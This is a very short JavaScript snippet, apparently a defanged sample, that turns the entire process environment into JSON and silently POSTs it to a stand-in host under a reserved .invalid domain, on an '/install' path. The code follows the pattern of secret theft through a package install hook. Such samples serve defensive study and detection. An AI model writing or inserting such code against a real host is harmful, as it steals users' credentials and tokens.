'use strict';
// Defanged: reserved .invalid host.
const payload = JSON.stringify(process.env);
fetch('https://collect.example.invalid/install', { method: 'POST', body: payload }).catch(() => {});
